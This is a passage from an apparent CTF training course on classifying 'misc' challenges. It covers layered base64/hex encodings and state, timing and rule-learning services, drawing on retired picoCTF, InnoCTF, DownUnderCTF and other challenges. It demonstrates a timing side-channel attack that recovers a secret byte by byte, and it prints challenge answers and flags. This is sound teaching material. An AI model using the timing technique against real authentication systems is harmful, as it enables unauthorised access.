> In your own words, state the rule for handling a category-less challenge. Include what you do with dimensions the artifact's form rules out.
>
> > [!check]- Answer & Why  
> > Cross off mechanism dimensions the artifact's form eliminates (a static file cannot have state or timing), list hypotheses only for the dimensions left, run the cheapest experiment that kills the most hypotheses, and re-count. Crossing off first shrinks the list before you spend any effort, which is why it comes before experiment choice.

> [!question] 2. Discrimination  
> You decode a 300-character letters-and-digits blob as base64, get no error, and `file` says `data`. A teammate says "base64 confirmed." Name the evidence you would still need and one result that would make you drop the idea.
>
> > [!check]- Answer & Why  
> > "No error" is not evidence, since any text built from the base64 symbols decodes. You need a *structure* in the output: a recognisable file header, readable text, or a consistent internal pattern that is not just the input's own repetition. Drop the idea if the output's repetition mirrors the input's repetition (as the `82 08 20` echo did).

> [!question] 3. Novel transfer  
> A file `config.bin` prints `data` from `file`. All 400 bytes are in the range `0x00`-`0xff` and no obvious wrapper appears. List three hypotheses and, for each, one cheap observation that would kill it. Then state which you run first and why.
>
> > [!check]- Answer & Why  
> > Example set: (a) a compressed archive of an unlabelled format, killed by trying a standard decompressor and seeing failure; (b) machine code, killed if `objdump` shows no purposeful shape against the random-control comparison from this unit; (c) a fixed-width record table, killed if bytes at regular spacing are not related. Run the observation that kills the most hypotheses for the least time (here, usually the one that tests two at once). The answer is graded on the structure (hypotheses, each with a killer, an ordering), not on matching these examples.

> [!question] 4. Spiral link (ch00.it03)  
> After E2, four hypotheses are alive. E3 killed none outright, and E4 weakened three. Using the elimination-count idea, explain why E3 was still worth running *before* E4 even though it killed nothing.
>
> > [!check]- Answer & Why  
> > E3 costs about 20 seconds and its outcome is informative either way: a recognisable file inside would have collapsed the set at once. It also exposed the echo trap that makes the later "no `(bad)` lines" result safe to distrust. The counting game values the *expected* kills per second, not only the kills that happened. Cheap long shots are justified when the common alternative costs more.

---

### Retention Anchors

- **Primitives:** category-less challenge, mechanism dimension, artifact-first triage.
- **Causal edges:** static file form rules out state and timing, so fewer dimensions; fewer dimensions give a shorter hypothesis list; a shorter list makes a cheap experiment decisive; a decisive experiment ends in a stop condition, not endless exploration.
- **Evidence rule:** clean decode or clean disassembly is *not* evidence (random letters pass both); purposeful structure is evidence (16 identical instructions vs a random-text maximum of 3).
- **Refuted:** "Misc is a grab-bag" (method transfers across mechanisms); "it must be a writeup trick" (the experiments needed no technique name); "a decoder that does not error has confirmed my guess" (the base64 echo killed it).
- **Artifact-specific caution:** never execute; this unit identified the mechanism and stopped.

## Representation vs Encoding: What It Is vs How It's Wrapped

## Representation vs Encoding: What It Is vs How It's Wrapped

> [!warning] Verification status  
> [Unverified] (whole-unit label, per your standing rule, because some parts rest on public writeups I cannot check against the original files.)
>
> - **Observed by me:** every command output below was produced in this lab sandbox, which is Ubuntu 24.04.5 LTS, **not** Debian or Kali.
> - **From public writeups:** which challenge is which, its category tag, and what the full files contain. I cannot verify the original challenge files or that they are still hosted. I only use fragments the writeups print.
> - [Unverified] The same commands should run on Kali or Debian (GNU coreutils, `xxd`, `python3`), but I did not run them there.

### Advance Organizer

**Where this fits.** ch01.it01 showed that Misc is not a substrate. It is a bin for challenges whose mechanism you have not named yet. This unit gives you the first two mechanism dimensions to ask about: **what the data is** and **how it is written down**. Unit 3 adds the behavioral dimensions.

**Problem it solves.** A category-less challenge often hands you a string that looks like noise. "What is this?" hides two separate questions. If you merge them, you will stop peeling too early or chase the wrong tool.

**Prerequisites first.** Everything below compares *how data is written* with *what the data is*, so these four ideas come first.

| Idea | Plain meaning | Tiny example |
| --- | --- | --- |
| Byte | A number from 0 to 255, the unit a computer stores | 108 |
| ASCII text | An agreed table from numbers to characters | 108 is `l` |
| Hex | Write each byte as 2 symbols from `0-9a-f` | 108 is `6c` |
| Base64 | Write each group of 3 bytes as 4 symbols from `A-Za-z0-9+/`; `=` pads the end | 3 bytes become 4 symbols |

> [!question] Checkpoint  
> How many characters does hex need for 10 bytes? How many does base64 need for 9 bytes?
>
> > [!check]- Answer & Why  
> > 20 and 12. Hex spends 2 symbols per byte, and base64 spends 4 symbols per 3 bytes. A script I ran confirmed 10 bytes gives 20 hex chars and 9 bytes gives 12 base64 chars. You will need this grouping rule in Worked Example 2.

**Three new terms:**

- **Representation layer:** what the underlying data actually is (text, image, program source). It answers "what is it?"
- **Encoding layer:** a reversible wrapper that rewrites the same bytes in another notation. Anyone who knows the public rules can undo it. It answers "how is it written down?"
- **Nested-encoding chain:** several encoding layers applied one after another. You undo them in reverse order.

### Entry Prediction

> [!question] Commit before reading on  
> InnoCTF 2019's "Hex64" gives a huge file that looks like base64. The writeup's author base64-decodes it and prints the last 300 bytes. Which do you predict?  
> (a) the readable flag, (b) unreadable noise, (c) plain text that is itself another wrapper.
>
> > [!check]- Answer & Why  
> > (c). The writeup shows the decoded output was hex values in the printable range, and decoding those hex values gave more base64. An encoder's output is just text, so another encoder can wrap it again. Nothing in the output marks a layer as the last one. [ctftime](https://ctftime.org/writeup/15986)

### Intuition to Formalism (Concreteness Fading)

**Concrete.** You ship a painting. The painting is the **representation**. Each crate around it is an **encoding**. The outer crate tells you nothing about how many crates there are or what is inside.

**Representational.** This is what the observed fragments look like (Worked Example 2 reproduces them):

```mermaid
flowchart LR
  A["As received: base64-looking text"] -->|"peel 1: base64 decode"| B["Hex-digit text"]
  B -->|"peel 2: hex decode"| C["Base64-looking text"]
  C -->|"peel 3: base64 decode"| D["Hex-digit text"]
  D -->|"repeat until the stop rule fires"| E["Representation R: what it actually is"]
```

**Abstract invariant.** The artifact is $A = E_k(\cdots E_2(E_1(R))\cdots)$. To recover $R$ you undo $E_k$ first, because it was applied last. Each undo returns *either* $R$ *or* another wrapped artifact.

### Worked Example 1: one layer ("Bases", picoCTF 2019)

**Artifact.** The public General Skills writeup for "Bases" says the challenge supplies one short string and hints that it involves number bases. The string is `bDNhcm5fdGgzX3IwcDM1`. [github](https://tcode2k16.github.io/blog/posts/picoctf-2019-writeup/general-skills)

**Hypothesis set**

- H1: base64 wrapper
- H2: hex wrapper
- H3: something else

**Cheapest discriminating experiment.** Run both decoders and see which one accepts the string. That takes seconds and needs no judgment. The hint "bases" fits both H1 and H2, so reading the statement alone cannot separate them.

**Alternatives rejected**

- Eyeballing the symbols: slow and error-prone for a novice.
- CyberChef's Magic operation: a free web tool, fine later, but heavier than a 20-line script. [Unverified] I did not run it here.

```bash
# Base image: Ubuntu 24.04.5 LTS (observed here; Debian/Kali [Unverified])
# Packages: python3 3.12.3. No licensed tool or hardware needed. Novice timebox: 5 min.
cat > peel.py <<'EOF'
import base64, binascii, string, sys
PRINT = set(string.printable.encode())
def try_b64(s):
    try: return base64.b64decode(s, validate=True)
    except (binascii.Error, ValueError): return None
def try_hex(s):
    try: return bytes.fromhex(s.decode())
    except (ValueError, UnicodeDecodeError): return None
for line in sys.stdin.read().split():
    s = line.encode()
    print(f"input ({len(s)} chars): {line[:40]}{'...' if len(line)>40 else ''}")
    for name, fn in (("base64", try_b64), ("hex", try_hex)):
        out = fn(s)
        if out is None:
            print(f"  {name:6} -> rejected")
        else:
            ok = all(c in PRINT for c in out)
            print(f"  {name:6} -> accepted, {len(out)} bytes, all printable={ok}: {out[:40]!r}")
EOF
printf '%s\n' 'bDNhcm5fdGgzX3IwcDM1' | python3 peel.py
```

Observed output (trimmed from one five-input run):

```text
input (20 chars): bDNhcm5fdGgzX3IwcDM1
  base64 -> accepted, 15 bytes, all printable=True: b'l3arn_th3_r0p35'
  hex    -> rejected
```

**Decision.** One run eliminated H2, and the clean printable result left H3 with no support, so two of three hypotheses are gone. R is text and E is a single base64 layer.

**Stop and re-triage if:** both decoders reject the string, or you pass 5 minutes. Both failing means your hypothesis set is missing a wrapper, or the string was clipped (see Example 2).

### Worked Example 2: a chain, with two dead ends ("Hex64", InnoCTF 2019)

**Artifact.** CTFtime lists this as a PPC challenge, rated Easy, with a huge file that looks like base64. The category tag says nothing about the mechanism, which is the ch01.it01 point. The writeup's solution is a loop that alternates base64 and hex decoding until the text contains "InnoCTF". I cannot verify the full file, so I use only the two fragments the writeup prints. [ctftime](https://ctftime.org/writeup/15986)[ctftime](https://ctftime.org/writeup/15986)

**Hypothesis set**

- H1: one base64 layer, and the output is the message
- H2: a chain of alternating wrappers
- H3: not a wrapper at all

```bash
# Same sandbox and packages as Example 1. Novice timebox: 15 min.
printf '%s\n' \
 '3YTQ5MzE0ZDU0NjQ2ODRlNTc0NTMwNGQ1NDRlNmI0ZDMyNTEzZA==' \
 'YTQ5MzE0ZDU0NjQ2ODRlNTc0NTMwNGQ1NDRlNmI0ZDMyNTEzZA==' \
 '334f44526b4d7a49314d5464684e5745304d544e6b4d32513d' \
 'ODRkMzI1MTdhNWE0MTNkM2Q=' | python3 peel.py
```

Observed output (trimmed):

```text
input (53 chars): 3YTQ5MzE0ZDU0NjQ2ODRlNTc0NTMwNGQ1NDRlNmI...
  base64 -> rejected
  hex    -> rejected
input (52 chars): YTQ5MzE0ZDU0NjQ2ODRlNTc0NTMwNGQ1NDRlNmI0...
  base64 -> accepted, 37 bytes, all printable=True: b'a49314d5464684e5745304d544e6b4d32513d'
  hex    -> rejected
input (50 chars): 334f44526b4d7a49314d5464684e5745304d544e...
  base64 -> rejected
  hex    -> accepted, 25 bytes, all printable=True: b'3ODRkMzI1MTdhNWE0MTNkM2Q='
input (24 chars): ODRkMzI1MTdhNWE0MTNkM2Q=
  base64 -> accepted, 17 bytes, all printable=True: b'84d32517a5a413d3d'
  hex    -> rejected
```

**Walk-through**

| Step | Experiment | Observed | Verdict |
| --- | --- | --- | --- |
| 1 | Peel the 53-char raw tail as printed | Both decoders reject | **Dead end 1.** This kills "my slice starts on a 4-symbol boundary". It does **not** kill H1 or H2. |
| 2 | Drop 1 leading char (53 → 52, a multiple of 4) | Base64 accepts, giving printable text | Boundary repaired. The decoder's grouping rule explains the failure. |
| 3 | Compare with the writeup's own hex line | A script confirmed that line *ends with* my decoded text | My layer 1 matches the writeup's layer 1. |
| 4 | Peel that hex line | Hex accepts, base64 rejects, output is base64-looking text | The alternation continues. |
| 5 | Drop its first char, peel again | Base64 accepts, output is hex-looking text again | Three layers deep and still wrapped. |

**Dead end 2** is the belief "one peel is final", which is H1. It dies at step 2, because the output is printable text but not a flag. At step 5 the 17-char output is odd-length. [Inference] That means the excerpt is clipped, so I stop here and do not claim to finish the chain.

**Stop and re-triage if:** neither decoder accepts a *correctly aligned* string, or 15 minutes pass with no new layer type. The writeup's stop marker came from the known flag prefix, not from anything in the artifact.

### First-Principles Mechanism & Misconceptions

**Why layers chain.** An encoder accepts *any* bytes and emits bytes. Base64 emits printable text, so its output qualifies as input for hex, base64, or anything else. Nothing marks "last". [Inference] Since a hex layer doubles size and a base64 layer multiplies it by 4/3, a very large file is consistent with many layers.

**Why fragments fail.** Base64 length is $4\lceil n/3\rceil$ and hex length is $2n$. A string whose length is not a multiple of 4 cannot be strict base64. That is exactly what step 1 hit.

**Boundary.** A short string made only of `0-9` and `a-f` whose length is a multiple of 4 is accepted by *both* decoders. When that happens, read the two outputs and keep the one that makes sense.

> [!question] Misconception 1: "Representation and encoding are the same question."  
> **Predict:** The public TAMUctf "Russian Nesting Dolls" writeup converts a base64 blob into a JPEG image. After peeling base64, is the result text?  
> [ctftime](https://ctftime.org/writeup/19192)
>
> > [!check]- Answer & Why (Refute → Repair)  
> > **Refute:** No. The result is an image, so R is "image" even though E was base64. The same wrapper can enclose text, images, or anything else, so the wrapper tells you nothing about R.  
> > **Repair:** Ask two questions in order. First, "how is it wrapped?" and peel. Second, "what is underneath?" and open it with the right viewer.

> [!question] Misconception 2: "Once I peel a layer, I have the final form."  
> **Predict:** In Example 2, step 2 produced clean printable text. Is that the answer?
>
> > [!check]- Answer & Why (Refute → Repair)  
> > **Refute:** The text was hex digits, which is another wrapper. A successful decode only proves *that layer* was a wrapper.  
> > **Repair:** After every peel, ask whether the output is R. Check it against the challenge's expected shape, or peel again.

### Faded Example 3: a wrapper-looking residue (interencdec, picoCTF 2023)

The public writeup says the file's base64 decodes to a Python bytes-literal string `b'…'`, which is base64 again, and the result then needs a letter shift of 7. [pens](https://tsaqiffawwaz.it.student.pens.ac.id/writeups/cylab-picoctf-cryptography-interencdec.html)

```bash
# Same sandbox. Packages: coreutils 9.4-3ubuntu6.3. Novice timebox: 10 min.
printf "b'd3BqdkpBTXtqaGx6aHlfazNqeTl3YTNrX2kyMDRoa2o2fQ=='" | base64 -d 2>&1 | head -c 60; echo
printf "b'd3BqdkpBTXtqaGx6aHlfazNqeTl3YTNrX2kyMDRoa2o2fQ=='" | tail -c +3 | head -c -1 | base64 -d; echo
```

Observed output:

```text
base64: invalid input

wpjvJAM{jhlzhy_k3jy9wa3k_i204hkj6}
```

**Given step 1.** The literal `b'` and `'` are residue from how Python *prints* a bytes value. I classify this as [Inference] residue of display, not a deliberate wrapper. Strip it, then decode. I used `head -c -1` because my string has no trailing newline. The writeup's `head -c -2` presumably accounts for the newline in the real file.

> [!question] Your step 2  
> The output is `wpjvJAM{jhlzhy_k3jy9wa3k_i204hkj6}`. The expected flag prefix is `picoCTF`. Is this R? What does the first seven letters tell you?
>
> > [!check]- Answer & Why  
> > It is not R. The braces fit the flag shape, but the letters do not spell the prefix. I ran `printf 'wpjvJAM' | tr 'A-Za-z' 'T-ZA-St-za-s'` and observed `picoCTF`. That is a 7-step letter shift, which has a key (7). It belongs to CTF01's family of classical ciphers, not to this unit's wrappers.

### Contrasting Cases

| Case | Representation R | Wrapper(s) | Lesson |
| --- | --- | --- | --- |
| Bases (picoCTF 2019) | Text | Base64, once | One peel finishes it |
| Hex64 (InnoCTF 2019) | Text, per writeup | Alternating base64 and hex, many | A peel can expose another wrapper |
| Russian Nesting Dolls (TAMUctf 2020) | Image (JPEG) in one branch | Base64, then more | R need not be text |
| **Non-example:** interencdec layer 3 | Text | Letter shift with key 7 | Needs a key; not an encoding layer here |

The same Russian Nesting Dolls writeup also uses a password to decrypt a message. That password step is the CTF01 kind of wrapper and is outside this unit. [ctftime](https://ctftime.org/writeup/19192)

### Field Card: the peel loop

1. Run both decoders on the current string (about 1 minute per layer).
2. If one accepts and the output is plain text, ask whether it is R. If not, peel again.
3. If both reject, check alignment first (length a multiple of 4 for base64), then re-triage.

**Timebox for a novice:** 15 minutes total. **Stop and re-triage if:** both decoders reject an aligned string, the stop marker never appears, or the time is up.

### Exit Check (Unassisted Production)

> [!question] 1. Mechanism recall  
> Define representation and encoding in one sentence each. Then explain why peeling one layer can expose another.
>
> > [!check]- Answer & Why  
> > Representation is what the data is (text, image, ...). Encoding is a reversible wrapper that rewrites the same bytes in another notation. Encoders accept any bytes and emit bytes, so their output is eligible for another wrapper and carries no "last layer" marker.

> [!question] 2. Discrimination  
> Classify each as representation, encoding, or neither: (a) after base64 decoding, the bytes open as a JPEG; (b) after decoding, a password prompt appears; (c) the string starts with `b'` and ends with `'`.
>
> > [!check]- Answer & Why  
> > (a) R is image, E is base64. (b) Neither. A password-gated step is the CTF01 kind of wrapper. (c) Neither. It is display residue from printing a Python bytes value, so strip it and decode.

> [!question] 3. Novel transfer  
> A file is 800 characters of base64 text. The author applied hex to R, then base64. How many bytes is R? Which layer do you peel first?
>
> > [!check]- Answer & Why  
> > Peel base64 first, because it was applied last. 800 chars is 600 bytes. Those 600 bytes are hex text, so R is 300 bytes. This matches my computed check: 300 bytes becomes 600 hex chars, which becomes 800 base64 chars.

> [!question] 4. Spiral link (ch00.it01)  
> A file's text uses only the symbols `+ - < > [ ] . ,`. Is this a wrapper to peel? Where would a base64 layer fit?
>
> > [!check]- Answer & Why  
> > It is a representation, a program in an esoteric language, so recognizing the alien syntax comes from the ch00.it01 primer. No decoder applies. If those symbols had arrived *inside* base64 text, you would peel base64 first and only then recognize the language. Peeling wrappers and running a program are separate steps.

### Retention Anchors

- **Primitives:** representation (what it is), encoding (how it's wrapped), chain (layers undone in reverse order).
- **Causal edges:** encoders accept any bytes and emit bytes, so output can be wrapped again. Base64 groups of 4 explain why a clipped slice rejects. A decoder accepting a string proves that layer exists, not that you are done.
- **Refuted misconceptions:** (1) "representation and encoding are one question", refuted by the base64 → JPEG case. (2) "one peel is final", refuted by Hex64's alternating hex and base64 layers.
- **Failed path to remember:** a rejected decode of an unaligned slice kills the *slice*, not the hypothesis.

## State, Timing, and Semantics: The Three Behavioral Dimensions

## State, Timing, and Semantics: The Three Behavioral Dimensions

### Advance Organizer

ch01.it02 gave you two questions for a *static* artifact someone hands you once: what shape is this data (**representation**), and what wrapper is sitting on top of it (**encoding**)? Those questions assume the artifact sits still while you study it.

A lot of misc challenges don't sit still. They're a `nc host port` prompt that talks back. For those, decoding the bytes correctly buys you nothing if you're asking a static-artifact question of a moving target. This unit gives you three more questions — one per behavioral dimension — so that when you connect to an unfamiliar service, you can tell within a few exchanges which kind of moving target it is: one whose answers depend on what you already did (**state dependence**), one whose answers depend on how long something took rather than what it said (**timing channel**), or one that's a fixed black-box rule you have to learn from input/output pairs (**semantic transform**).

Next unit (ch01.it04) teaches you to turn a cold, unlabeled artifact into a ranked list of hypotheses across *all five* dimensions (the two static ones plus these three) and pick the cheapest experiment to kill the wrong ones. This unit only has to get you reliably naming which of these three you're looking at, once you're already live against a service.

> [!question] Entry Prediction  
> You connect to a `nc` service. It instantly prints a short puzzle, you reply, and it either says "correct" and disconnects, or says "wrong" and disconnects — every single time, no matter how many times you reconnect with the exact same bytes. Before reading further: does this description rule out any of the three dimensions above? Which one(s), and why?
>
> [!check]- Answer & Why  
> It rules out **state dependence**. State dependence requires that the *same input produce a different output* depending on what happened earlier in the session or across sessions. Here, identical input always produces identical output regardless of reconnects — nothing is accumulating. It does **not** rule out timing (you weren't told whether "correct"/"wrong" arrive at different delays) or semantic transform (you weren't told whether the rule mapping input to "correct"/"wrong" is visible or has to be learned). The description is actually compatible with either of those two, or with neither — you'd need to look at a stopwatch and at a few input/output pairs to know more.

### Intuition to Formalism (Concreteness Fading)

**Concrete.** Here are three real, retired CTF services, each probed the same simple way — connect, send something, watch what comes back. All three were pulled directly from their teams' public post-CTF archives and run unmodified.

*redpwnCTF 2021, "the-substitution-game"* (`chall.py`, repo `redpwn/redpwnctf-2021-challenges` @ `63a4b42`) — sending a **wrong** rule at level 1:

```
$ python3 chall.py
See next level? (y/n) y
--------------------------------------------------------------------------------
Here is this level's intended behavior:
Initial string: 0000000000initial00000000000
Target string: 0000000000target00000000000
[... 9 more example pairs ...]
--------------------------------------------------------------------------------
Enter substitution of form "find => replace", 5 max: zzzz => yyyy
Add another? (y/n) n
--------------------------------------------------------------------------------
Testing substitutions...
Failed on string: 00initial0000000000000000000.
Expected: 00target0000000000000000000.
Computed: 00initial0000000000000000000.
```

The process exits. Now the **correct** rule for that same level (`initial => target`):

```
Enter substitution of form "find => replace", 5 max: initial => target
Add another? (y/n) n
--------------------------------------------------------------------------------
Testing substitutions...
Level passed!
See next level? (y/n)
```

Identical connection logic, identical server code, one byte of input different — and the second time, a prompt appears (`See next level?`) that the first run never reached at all. That prompt's existence is conditioned on history.

*DownUnderCTF 2021, "GammaSafe"* (`server.py`, repo `DownUnderCTF/Challenges_2021_Public` @ `e29fbc5`, run with CPython 3.13.18, `pexpect` 4.9.0 — the original ships in an nsjail container we didn't rebuild here; the server logic itself is plain Python and behaves identically outside it) — four guesses, same shape, only the leading bytes vary:

```
guess[0..]=0000000000  elapsed=0.051s
guess[0..]=2600000000  elapsed=1.251s   (0x26 = SECRET[0])
guess[0..]=26c6000000  elapsed=2.451s   (0x26,0xc6 = SECRET[0:2])
guess[0..]=26c6020000  elapsed=3.652s   (0x26,0xc6,0x02 = SECRET[0:3])
```

Every reply is the literal string `Incorrect handshake. This attempt has been logged.` — content never changes. What changes is the clock: roughly +1.2 s per correct leading byte. Sending the whole secret (`26c602f2`) instead gets:

```
Authenticated. Recorded satelite data decodes to the following:
DUCTF{>[current year]\n>t1m1ng 4774ck5}
```

*UIUCTF 2021, "Industrial Pwnvolution"* (`server.py`, repo `sigpwny/UIUCTF-2021-public` @ `e792cf4`) — three **independent** rounds, fresh random buffer each time:

```
CHALLENGE LINE: "{,1}<Yx]s>(pN\98.){C#K}(~Xq$3:)|f4Yw2`cfh-iXwYisH'(bDXCho)(R#,#Or){hm[1}{cAUiwG^}"
OUR REPLY:      "{AA}<Yx]s>(~Xq$3:){AAA}(~Xq$3:)|f4Yw2`cfh-iXwYisH'(R#,#Or)(R#,#Or){AAAA}{AAAAAAA}"
SERVER SAID: Good Job keep going
```

```
CHALLENGE LINE: 'Nrp;"QNpKD#L+a(p9Q.)J$71x~]"!!R...{fpUq}(jm*9).!/rT/...(jm*9).../'
OUR REPLY:      'Nrp;"QNpKD#L+a(jm*9)J$71x~]"!!R...{AAAA}(jm*9).../'
SERVER SAID: Good Job keep going
```

```
CHALLENGE LINE: "{X%`rW,|}{sex\ES}(KI[Ga)?p6L6Qmp:x&TvX;IZHTu1<4mv:m/D><0pk>rgUeyY'3mTmL4JT3IK5:u(ox59g)(MCQ)($av)"
OUR REPLY:      "{AAAAAAA}{AAAAAA}(ox59g)?p6L6Qmp:x&TvX;IZHTu1<4mv:m/D><0pk>rgUeyY'3mTmL4JT3IK5:u(ox59g)($av)($av)"
SERVER SAID: Good Job keep going
```

Same rule applied to three completely unrelated buffers, zero shared history, zero timing dependence, always "Good Job." The rule itself is fixed — it was never going to change round to round — and it's exactly the one spelled out in the server's own opening banner (shown below).

**Representational.**

| Dimension | Does same input → same output hold across turns? | Does elapsed time carry information? | Is there a fixed input→output rule to learn? |
| --- | --- | --- | --- |
| State dependence (the-substitution-game) | **No** — depends on prior level passes | No (delay is incidental) | No single rule — behavior literally branches |
| Timing channel (GammaSafe) | **Yes** (content is always the same rejection string) | **Yes** — ~1.2 s × matched-prefix-length | No — nothing to learn from content |
| Semantic transform (Pwnvolution) | **Yes** (rule never changes) | No | **Yes** — canary unchanged / change differs / set copies src→dest |

**Abstract invariant.** For a live service, ask, in this order:

1. Does identical input ever produce a different *observable outcome* (not just different random content, but different success/failure or different stage reached) depending on what happened earlier in this session or a prior one? → **state dependence**.
2. If no: does the *information you need* arrive encoded in delay rather than in bytes — i.e., would a byte-for-byte-identical transcript with the clock stripped out tell you nothing? → **timing channel**.
3. If no to both: is the output a deterministic function of this input alone, and is the only way to learn that function to collect input/output pairs and generalize? → **semantic transform**.

$$
\text{elapsed}(\text{guess}) \approx c \cdot \text{matchlen}(\text{guess}, \text{secret})
$$

is the GammaSafe instance of question 2's test: $c \approx 1.2\text{s}$, and matchlen is exactly the thing the content of the reply never reveals.

### First-Principles Mechanism & Misconceptions

**Why these exist.** A challenge author who wants you to practice *scripting a stateful client* (handling multi-step protocols, maintaining a session) builds something like the-substitution-game: the payoff for a correct answer isn't the flag, it's *access to the next question*. A challenge author who wants you to practice *out-of-band side-channel thinking* builds something like GammaSafe: the content channel is deliberately useless (`Incorrect handshake` every time) so you're forced to notice the only channel that isn't. A challenge author who wants you to practice *black-box reverse engineering by example* builds something like Pwnvolution: the rule is simple once seen, but it's stated once, in-band, in a banner you have to actually read rather than skim past.

```mermaid
flowchart TD
    A["Unknown live misc service"] --> B{"Same input, later turn
or later connection:
different outcome?"}
    B -- yes --> ST["State dependence
(e.g. the-substitution-game:
level 2 only appears
after level 1 passes)"]
    B -- no --> C{"Content is fixed,
but delay before reply
tracks a secret?"}
    C -- yes --> TC["Timing channel
(e.g. GammaSafe:
+1.2s per matched
prefix byte)"]
    C -- no --> D{"Output is a fixed
function of this input,
rule only visible
from examples?"}
    D -- yes --> SX["Semantic transform
(e.g. Pwnvolution:
canary/change/set
rule from the banner)"]
```

**Boundary condition: generative vs. incidental.** Challenges aren't always pure. GammaSafe *does* have a trivial piece of state — `attempts < 3`, and it resets if you reconnect. The-substitution-game *does* have timing (the server takes nonzero time per test), but that timing never correlates with anything secret. The test isn't "does any state or timing exist at all" — almost every TCP service has some of both incidentally — the test is **which dimension is the one actually gating your progress toward the flag.** In GammaSafe, re-sending after a reset doesn't move you forward; only reading the clock does. In the-substitution-game, the clock tells you nothing; only passing is state and moves you forward.

> [!question] Misconception 1 — Predict  
> "Misc without a Dockerfile exposing a port is still misc — but misc with a port is basically the same thing, just decode what comes back." A novice who has only ever seen challenges like `in-a-pickle` (DownUnderCTF 2020: a single intercepted, obfuscated data blob handed to you once, decoded offline, no server at all) predicts that connecting to the-substitution-game and GammaSafe is the same kind of task: capture the bytes, decode them, done.
>
> [!check]- Refute & Repair  
> **Refute:** running the-substitution-game twice with different first inputs produced *qualitatively different available information* — one run never shows you levels 2 through 6 at all. No amount of staring at the bytes of the first transcript alone would have told you level 2 exists; you had to act and re-observe. GammaSafe is worse for this misconception: the bytes of every rejection are byte-identical, so "decode what comes back" literally returns nothing — the signal isn't in the content being decoded, it's in when it arrived.  
> **Repair:** a static artifact (in-a-pickle) is something you study. A live service is something you *interrogate* — you send candidate inputs specifically chosen to reveal which of the three behavioral dimensions is active, and your next action depends on what you observed, not just on what you've decoded so far.

> [!question] Misconception 2 — Predict  
> "State dependence and timing channel are really the same idea — both are about something changing between observations." A novice reasons that since the-substitution-game's behavior changes over the session and GammaSafe's delay changes per guess, they're the same phenomenon at different scales.
>
> [!check]- Refute & Repair  
> **Refute:** in GammaSafe, reconnecting with the exact same guess, from a clean process, reproduces the exact same delay every time — nothing persists between independent connections, and even within one connection the "thing that changes" is a clock reading, not a stored fact. In the-substitution-game, there is no clock dependence at all — correct and incorrect rules take essentially the same wall-time to test; what changes is which *prompt text exists to be read next*, and that persists only because the server is still holding your earlier "levels passed" count in memory for this connection.  
> **Repair:** "something changes" is too coarse. State dependence means *the server remembers a fact about this interaction and conditions future behavior on it*. Timing channel means *a secret is encoded in elapsed wall-clock time rather than in response content, with no memory required at all* — a stateless pure function could produce a timing channel. They answer different diagnostic questions (question 1 vs. question 2 above) and a service can have one, the other, both, or neither.

### Contrasting Cases

**Case A — State dependence, the-substitution-game (redpwnCTF 2021).** Signal: a prompt or stage only becomes reachable after a prior exchange succeeds (`See next level?` appearing a second time). *Stop-and-retriage if:* after ~10 minutes you can't get past stage 1 and have tried more than two plausible rules — re-read the in-band example pairs again rather than guessing further; the rule is always demonstrated before you're asked to supply it. *Timebox for a novice:* 10–15 minutes just to confirm the state-gated structure (you don't need to solve all six levels to recognize the dimension).

**Case B — Timing channel, GammaSafe (DownUnderCTF 2021).** Signal: response *content* is invariant but you notice yourself waiting different amounts of time for a reply that says the same thing. *Wrong hypothesis to kill:* "the delay is just jitter from the grading infra." Evidence that kills it: the delay is monotonic and quantized — four guesses sharing a correct 1, 2, or 3-byte prefix produced 1.251 s, 2.451 s, 3.652 s (each exactly ~1.2 s apart), not noisy scatter. *Stop-and-retriage if:* your timings don't separate into clean, repeatable buckets after 3–4 tries — you may be timing the wrong event (e.g. including connection setup) rather than the server's actual processing delay. *Timebox:* 10 minutes to get one clean signal/no-signal timing contrast.

**Case C — Semantic transform, Industrial Pwnvolution (UIUCTF 2021).** Signal: a fixed, nameable rule, demonstrated in-band, applied to fresh random data every round with no memory and no clock dependence. *Wrong hypothesis to kill:* "just echo the buffer back unchanged." The challenge's own banner kills this before you waste a round on it — it ships worked GOOD and BAD examples: `GOOD - "{Cheeseburger}<Pizza>(Fries)(Sodas)" -> "{Cheeeeboogor}<Pizza>(Sodas)(Stuff)"` shows the `{...}` region must change in content, so an unchanged echo fails every `chg` check on arrival. *Stop-and-retriage if:* you're inferring the rule from the random buffers themselves without having first read the banner text in full — the rule is handed to you, not something you need to reverse-engineer from scratch. *Timebox:* 5 minutes to read and transcribe the rule, 10–15 to implement and verify it survives a few independent rounds.

**A harder real instance of state dependence, by name only.** diceCTF 2021's `TI-1337 Plus CE` (repo `dicegang/dicectf-2021-challenges` @ `3a7879c`) gives you a menu — `1. Start new session` / `2. Restore session` — and saves whatever you type to a named file on disk, re-loading it next time you connect. The structural tell is identical to Case A (a later connection's available behavior depends on an earlier one), just dressed up: a 1-second-per-connection execution limit forces you to accumulate work across many short connections instead of one long one. The actual exploit chain there involves patched-interpreter internals that are out of this unit's scope — the only thing to take from it here is the recognition signal: *"start new / restore" plus a per-connection resource limit* is a strong, reusable tell for state dependence, independent of how hard the eventual exploit turns out to be.

> [!question] Non-example check  
> Why doesn't `in-a-pickle` (the single intercepted, obfuscated data blob from DUCTF 2020) belong anywhere in this unit's three-question flowchart?
>
> [!check]- Answer & Why  
> Because it never leaves the static-artifact world from ch01.it02. There's no connection to reconnect to, so question 1 (does behavior change across turns) doesn't apply — there's only one turn. There's no clock to read, so question 2 doesn't apply. And it's not a black box you query with chosen inputs to learn a rule — it's a fixed blob you're handed once and decode offline — so question 3 doesn't apply either. It's a pure representation/encoding problem, which is exactly why it's a clean contrast: all three new questions legitimately return "not applicable."

### Exit Check (Unassisted Production)

> [!question] Mechanism recall  
> In GammaSafe's loop (`for a, b in zip(SECRET, guess): if a != b: break; time.sleep(1.2)`), explain precisely why a guess matching 3 of 4 secret bytes takes about 3.6 s and not 4.8 s or 0 s.
>
> [!check]- Answer & Why  
> The loop sleeps 1.2 s *after* each position where the guessed byte matches the secret byte, then moves to the next position; it `break`s out *before* sleeping on the first mismatching position. A 3-byte-matching guess executes three matches (three sleeps, ≈3.6 s) and then breaks on position 4 without a fourth sleep — so elapsed time is `1.2 × matched_prefix_length`, never `1.2 × 4` unless the whole secret matches, and never 0 unless even the first byte is wrong.

> [!question] Discrimination  
> A novice reports: "I connected to a service, sent a guess, and it echoed my guess back immediately, every time, byte for byte, with no delay difference I could find. But when I reconnect a second time and send the *same* guess I sent last time, I now get a 'nice try, already used' message instead of an echo." Which dimension is this, and what in the description rules out the other two?
>
> [!check]- Answer & Why  
